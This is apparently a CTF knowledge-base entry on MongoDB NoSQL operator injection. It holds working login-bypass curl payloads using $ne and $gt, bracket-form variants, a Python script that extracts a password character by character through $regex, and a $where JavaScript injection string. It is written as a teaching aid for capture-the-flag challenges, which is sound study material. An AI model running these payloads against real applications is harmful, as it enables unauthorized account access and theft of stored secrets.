---
id: nosql-injection
category: WEB
tags: [nosql, nosql-injection, mongodb, mongo, operator-injection, ne-operator, gt-operator, regex-injection, auth-bypass, login-bypass, blind-nosql, json-body, where-injection, javascript-injection, injection]
tools: []
manuals: []
title: "NoSQL injection: operator injection (MongoDB) for auth bypass and blind extraction"
difficulty: medium
created: 2026-12-14
updated: 2026-12-14
related: [sqli-union-authbypass, sql-injection-second-order, command-injection]
---

## How to recognize this pattern

- The backend is a NoSQL store (MongoDB is by far the most common in CTF; also CouchDB) and the login
  / search / filter takes your input into a query. Signals: a Node/Express + Mongoose stack, a JSON
  request body, a `username`/`password` login that errors oddly on `{` or an array.
- The app accepts a **JSON body** (or `application/x-www-form-urlencoded` with bracket syntax like
  `user[$ne]=`), so you can smuggle a query **operator** where the app expects a scalar string.
- Classic tell: the password check is `db.users.findOne({user: input.user, pass: input.pass})` — if
  `input.pass` can become an object `{$ne: null}`, the comparison is no longer "equals the password".

## The core idea

SQL injection breaks out of a string with quotes; NoSQL injection does **not** need quotes — it
abuses the fact that the query language takes structured objects. Turning a string parameter into
`{$ne: null}`, `{$gt: ""}`, or `{$regex: "..."}` changes the query's meaning without any syntax break.

## Method

### 1. Auth bypass (operator injection)

If the login accepts JSON, send operators instead of strings:
```bash
# $ne null  -> "password is not null" matches the first/admin user
curl -s "$B/login" -H 'Content-Type: application/json' \
  -d '{"user":"admin","pass":{"$ne":null}}'

# don't know the username either? make both always-true, often returns the first doc (admin)
curl -s "$B/login" -H 'Content-Type: application/json' \
  -d '{"user":{"$gt":""},"pass":{"$gt":""}}'
```

Form-encoded endpoints (PHP/Express `qs` parser) accept the bracket form:
```
user[$ne]=x&pass[$ne]=x
user[$gt]=&pass[$gt]=
```

### 2. `$regex` blind extraction (dump a secret field char-by-char)

When the response differs between "login ok" and "login fail" but you can't read the field directly,
pin the known user and brute-force the secret field with an anchored regex prefix:
```python
import requests, string
B = "<CHALLENGE_URL>/login"
known = ""
alphabet = string.printable  # narrow it (hex/base64) once you see the format
while True:
    for c in alphabet:
        # regex-special chars must be escaped inside the prefix
        prefix = (known + c).replace("\\", "\\\\").replace(".", "\\.")
        r = requests.post(B, json={"user": "admin", "pass": {"$regex": f"^{prefix}"}})
        if "dashboard" in r.text or r.status_code == 302:   # the "login ok" signal
            known += c
            print(known)
            break
    else:
        break   # no char extended the prefix -> done
print("recovered:", known)
```

### 3. Server-side JS injection (`$where` / `mapReduce`)

Older MongoDB with `$where` runs JavaScript server-side — if your input reaches it, you get boolean
exfiltration or even timing: `'; return this.pass[0]=='a' || '1'=='2`. Treat it like blind SQLi on a
JS predicate. (`$where` is disabled by default on modern MongoDB; try it, don't rely on it.)

## Gotchas

- The injection only works if the framework **parses your input into an object**. A raw string
  endpoint that does `String(input)` is immune — look for JSON bodies or the `user[$ne]` bracket
  parser first.
- `$regex` extraction needs a reliable boolean oracle (status code, redirect, body length). Calibrate
  the "true" vs "false" response on a known value before looping.
- Escape regex metacharacters in your prefix or `.` will match any char and corrupt the extraction.
- Mongoose casts: if a field is typed as `String` in the schema, an object operator may be rejected —
  the untyped/`Mixed` fields are the ones that bite.

## Related / Cross-reference

- `sqli-union-authbypass` / `sql-injection-second-order`: the SQL analogue; same oracle-driven blind
  extraction logic, different break-out.
- `command-injection`: if `$where`/JS injection reaches a `child_process` sink, it escalates to RCE.
